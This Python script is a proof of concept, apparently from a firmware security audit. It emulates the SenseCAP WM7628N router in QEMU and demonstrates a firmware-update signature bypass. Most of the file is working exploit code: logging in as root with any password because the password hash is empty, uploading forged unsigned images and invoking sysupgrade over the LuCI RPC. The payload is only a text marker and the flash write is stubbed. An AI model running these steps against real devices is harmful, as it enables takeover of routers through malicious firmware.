#!/usr/bin/env python3
"""Full-system QEMU PoC for the SenseCAP WM7628N firmware-update signature bypass (B06-27).

Boots the vendor rootfs once with the IotAgentQemu live harness (qemu-system-mipsel -M malta,
kernel 4.19; the firmware's own uhttpd / LuCI / rpcd / fwtool / sysupgrade) and plays the attack
over plain HTTP against the forwarded port, exactly like the LuCI "Backup / Flash Firmware" page:

    upload (POST /cgi-bin/cgi-upload -> /tmp/firmware.bin)
    -> /sbin/sysupgrade --test /tmp/firmware.bin        (flash.js:203)
    -> /sbin/sysupgrade /tmp/firmware.bin               (flash.js:333, "Continue")

Every guest command and every raw HTTP request/response is written to a JSON log (--out).

    export PATH=$HOME/.local/go/bin:$HOME/.conda/envs/iotverify/bin:$PATH
    cd ~/IotAgentQemu
    ~/.conda/envs/iotverify/bin/python emu_poc.py --rootfs <unpacked rootfs> \
        --nosig forged_nosig.bin --vendorsig forged_vendorsig.bin --out emu_log.json

Before booting, delete etc/config/.mwan3.config from the COPY used for emulation: it is an mwan3
runtime state file that the harness profiler cannot parse (it is unrelated to the upgrade chain).

Environment facts that differ from the real device (each is logged as a step):
  * the harness init is not procd: rpcd is started by hand and the ubus `system` object is absent,
    so the final hand-off (`ubus call system sysupgrade`, sysupgrade:378) returns "Not found";
  * the Malta machine has no MT7628 device tree, so /tmp/sysinfo/board_name is absent. The real
    board name ("sensecap,wm7628n") is written to that file before the checks are repeated;
  * there is no firmware MTD partition, so for the write step a stand-in `mtd` that only records its
    arguments and hashes its stdin is put in front of PATH.
The payload of the forged files is a text marker - it is NOT working firmware.
"""
import argparse
import hashlib
import json
import re
import secrets
import sys
import time
from pathlib import Path

sys.path.insert(0, "/home/tangzhizhuo/IotAgentQemu")
sys.path.insert(0, "/home/tangzhizhuo/FirmwareUpdateAudit/tools/emu")
import emu_boot_probe as E  # noqa: E402
from experiments.mvp_guardrailed_harness.run_dcal37_emulation_benchmark import (  # noqa: E402
    build_adapter_from_profile, discover_companion_init_daemons)
from experiments.mvp_guardrailed_harness.resource_closure import discover_firmware_profile  # noqa: E402
from experiments.mvp_guardrailed_harness.contracts import BootProfileSpec, KvOrigin, KvProvenanceEntry  # noqa: E402
from experiments.mvp_guardrailed_harness.family_live_backend import FamilyLiveRuntime  # noqa: E402

BOARD = "sensecap,wm7628n"  # /etc/board.d/02_network:88 and supported_devices of the stock image


def http(port, method, path, headers=None, body=None, timeout=120.0):
    """Raw HTTP/1.1 request; returns (status line, header dict, body) with chunked framing removed."""
    hdrs = {"Host": "192.168.168.1", "Connection": "close"}
    hdrs.update(headers or {})
    if body is not None and "Content-Length" not in hdrs:
        hdrs["Content-Length"] = str(len(body))
    req = ("%s %s HTTP/1.1\r\n" % (method, path)) + "".join("%s: %s\r\n" % kv for kv in hdrs.items()) + "\r\n"
    import socket
    s = socket.create_connection(("127.0.0.1", port), timeout=timeout)
    s.sendall(req.encode() + (body or b""))
    chunks = []
    while True:
        try:
            b = s.recv(65536)
        except socket.timeout:
            break
        if not b:
            break
        chunks.append(b)
    s.close()
    raw = b"".join(chunks)
    head, _, data = raw.partition(b"\r\n\r\n")
    lines = head.decode("latin1").split("\r\n")
    hm = {}
    for ln in lines[1:]:
        k, _, v = ln.partition(":")
        hm.setdefault(k.strip().lower(), []).append(v.strip())
    if any("chunked" in v.lower() for v in hm.get("transfer-encoding", [])):
        out = b""
        while data:
            ln, _, rest = data.partition(b"\r\n")
            n = int(ln.split(b";")[0] or b"0", 16)
            if n == 0:
                break
            out += rest[:n]
            data = rest[n + 2:]
        data = out
    return lines[0], hm, data


def main() -> None:
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--rootfs", required=True)
    ap.add_argument("--nosig", required=True, help="forged file without any signature")
    ap.add_argument("--vendorsig", required=True, help="same payload with the stock signature block attached")
    ap.add_argument("--out", required=True, help="JSON log")
    ap.add_argument("--boot-timeout", type=float, default=180.0)
    a = ap.parse_args()

    rootfs = Path(a.rootfs).resolve()
    images = {k: Path(p).resolve() for k, p in (("nosig", a.nosig), ("vendorsig", a.vendorsig))}
    log = {"poc": "B06-27 emu_poc", "date": time.strftime("%Y-%m-%d %H:%M:%S"), "rootfs": str(rootfs),
           "images": {k: {"file": p.name, "size": p.stat().st_size, "sha256": hashlib.sha256(p.read_bytes()).hexdigest()}
                      for k, p in images.items()},
           "steps": []}
    t0 = time.time()

    def step(**rec):
        rec["t"] = round(time.time() - t0, 2)
        log["steps"].append(rec)
        print(json.dumps(rec, ensure_ascii=False)[:220], flush=True)

    profile = discover_firmware_profile(rootfs, firmware_id=rootfs.name)
    kernel = E.kernel_for(profile.arch)
    adapter, factory_kv = E.build_adapter_from_profile(profile, rootfs)
    prov = {k: KvProvenanceEntry(key=k, value=v, origin=KvOrigin.FACTORY) for k, v in factory_kv.items()}
    spec = BootProfileSpec(firmware_id=adapter.family_id, arch=adapter.arch, rootfs_path=str(rootfs),
                           builtin_shim_ids=list(adapter.default_builtin_shims), factory_kv=factory_kv,
                           synth_kv={}, var_overlays={}, init_daemons=discover_companion_init_daemons(profile, rootfs),
                           timeout_s=a.boot_timeout)
    rt = FamilyLiveRuntime(adapter, rootfs, kernel_path=kernel, boot_timeout_s=a.boot_timeout,
                           readiness_wait_s=20.0, enable_resource_closure=True, max_closure_rounds=2)
    try:
        info = rt.boot(spec, prov)
        log["boot"] = {k: info.get(k) for k in ("boot_outcome", "ok", "host_port", "port_forwards", "readiness", "boot_s", "arch")}
        log["kernel"] = str(kernel)
        log["qemu_command"] = " ".join(rt.vm._qemu_command())
        step(kind="boot", **log["boot"])
        if not info.get("ok"):
            raise RuntimeError("boot did not reach a ready web server")
        port = info["host_port"]

        def guest(name, cmd, timeout=60.0):
            rc, out = rt._run_guest(cmd, timeout=timeout)
            step(kind="guest", name=name, cmd=cmd, rc=rc, out=out)
            return rc, out

        def req(name, method, path, headers=None, body=None, shown=None):
            status, hm, data = http(port, method, path, headers, body)
            step(kind="http", name=name, method=method, path=path, request=shown,
                 status=status, set_cookie=hm.get("set-cookie"), location=hm.get("location"),
                 x_login_required=hm.get("x-luci-login-required"), body=data.decode("latin1"))
            return status, hm, data

        # --- harness environment (procd is not the init) -------------------------------------------
        guest("wait_crng", "i=0; while [ $i -lt 40 ]; do dmesg | grep -q 'crng init done' && break; sleep 2; i=$((i+1)); done; dmesg | tail -1", 120.0)
        guest("start_rpcd", "( /sbin/rpcd >/tmp/rpcd.log 2>&1 & ); sleep 3; ubus list | tr '\\n' ' '; echo")
        # --- device facts ---------------------------------------------------------------------------
        guest("no_ucert_binary", "ls -l /usr/bin/ucert 2>&1")
        guest("require_image_signature_never_set", "grep -rn REQUIRE_IMAGE_SIGNATURE /lib /etc /sbin 2>/dev/null")
        guest("root_password_hash_empty", "head -1 /etc/shadow")
        guest("board_name_on_malta", "ls -l /tmp/sysinfo/board_name 2>&1")
        # --- authentication: factory root has an empty password hash => any password is accepted ----
        wrong = "wrong-" + secrets.token_hex(4)
        log["wrong_password"] = wrong
        form = {"Content-Type": "application/x-www-form-urlencoded"}
        req("login_control_unknown_user", "POST", "/cgi-bin/luci", form,
            ("luci_username=nosuchuser&luci_password=%s" % wrong).encode(),
            shown="luci_username=nosuchuser&luci_password=%s" % wrong)
        status, hm, _ = req("login_root_wrong_password", "POST", "/cgi-bin/luci", form,
                            ("luci_username=root&luci_password=%s" % wrong).encode(),
                            shown="luci_username=root&luci_password=%s" % wrong)
        m = re.search(r"sysauth=([0-9a-f]+)", (hm.get("set-cookie") or [""])[0])
        sid = m.group(1) if m else ""
        log["session_id"] = sid
        if not sid:
            raise RuntimeError("login with a wrong password did not yield a session - PoC precondition failed")
        rpc_h = {"Content-Type": "application/json", "Cookie": "sysauth=" + sid}

        def rpc(name, args):
            body = json.dumps({"jsonrpc": "2.0", "id": 1, "method": "call",
                               "params": [sid, "file", "exec", {"command": "/sbin/sysupgrade", "params": args}]})
            status, hm, data = http(port, "POST", "/cgi-bin/luci/admin/ubus", rpc_h, body.encode())
            step(kind="rpc", name=name, args=args, http_status=status, result=data.decode("latin1"))
            return data

        def upload(tag):
            data = images[tag].read_bytes()
            b = "----PoCBoundary7MA4YWxkTrZu0gW"
            parts = [
                ("--%s\r\nContent-Disposition: form-data; name=\"sessionid\"\r\n\r\n%s\r\n" % (b, sid)).encode(),
                ("--%s\r\nContent-Disposition: form-data; name=\"filename\"\r\n\r\n/tmp/firmware.bin\r\n" % b).encode(),
                ("--%s\r\nContent-Disposition: form-data; name=\"filedata\"; filename=\"firmware.bin\"\r\n"
                 "Content-Type: application/octet-stream\r\n\r\n" % b).encode(),
                data, ("\r\n--%s--\r\n" % b).encode()]
            req("upload_" + tag, "POST", "/cgi-bin/cgi-upload", {"Content-Type": "multipart/form-data; boundary=" + b},
                b"".join(parts), shown="multipart/form-data: sessionid=<sid>, filename=/tmp/firmware.bin, "
                "filedata=%s (%d bytes)" % (images[tag].name, len(data)))

        def on_device(tag):
            guest("sha256_on_device_" + tag, "sha256sum /tmp/firmware.bin")
            guest("signature_present_" + tag,
                  "rm -f /tmp/x.ucert; fwtool -q -s /tmp/x.ucert /tmp/firmware.bin; echo fwtool_-s_rc=$?")

        def validate(name, prefix=""):
            guest(name, "%s/usr/libexec/validate_firmware_image /tmp/firmware.bin; echo validate_rc=$?" % prefix)

        # --- 1. forged image WITHOUT any signature --------------------------------------------------
        upload("nosig"); on_device("nosig")
        validate("validate_nosig_board_name_missing")
        guest("set_real_board_name", "mkdir -p /tmp/sysinfo; echo %s > /tmp/sysinfo/board_name; cat /tmp/sysinfo/board_name" % BOARD)
        validate("validate_nosig")
        rpc("sysupgrade_test_nosig", ["--test", "/tmp/firmware.bin"])
        rpc("sysupgrade_flash_nosig", ["/tmp/firmware.bin"])
        guest("write_path_mtd_stand_in",
              "mkdir -p /tmp/fb; printf '#!/bin/sh\\necho mtd $* >> /tmp/fb/mtd.log\\ncat | sha256sum\\n' > /tmp/fb/mtd; chmod 755 /tmp/fb/mtd; rm -f /tmp/fb/mtd.log")
        guest("write_path_default_do_upgrade",
              "PATH=/tmp/fb:$PATH; . /lib/upgrade/common.sh; PART_NAME=firmware; default_do_upgrade /tmp/firmware.bin; echo upgrade_rc=$?; cat /tmp/fb/mtd.log")
        # --- 2. same payload with the stock image's signature block attached ------------------------
        upload("vendorsig"); on_device("vendorsig")
        validate("validate_vendorsig")
        rpc("sysupgrade_test_vendorsig", ["--test", "/tmp/firmware.bin"])
        # --- counterfactual: the same checks with signature enforcement switched on (never is) ------
        validate("validate_vendorsig_REQUIRE_IMAGE_SIGNATURE_1", "REQUIRE_IMAGE_SIGNATURE=1 ")
        guest("sysupgrade_test_REQUIRE_IMAGE_SIGNATURE_1",
              "REQUIRE_IMAGE_SIGNATURE=1 /sbin/sysupgrade --test /tmp/firmware.bin; echo sysupgrade_rc=$?")
    except Exception as exc:  # keep the log even when a step fails
        log["error"] = "%s: %s" % (type(exc).__name__, exc)
        print("ERROR", log["error"], flush=True)
    finally:
        try:
            rt.close()
            log["closed"] = True
        except Exception as exc:
            log["close_error"] = str(exc)
        Path(a.out).write_text(json.dumps(log, ensure_ascii=False, indent=1) + "\n")
        print("log written:", a.out, "steps:", len(log["steps"]))
    sys.exit(1 if log.get("error") else 0)


if __name__ == "__main__":
    main()
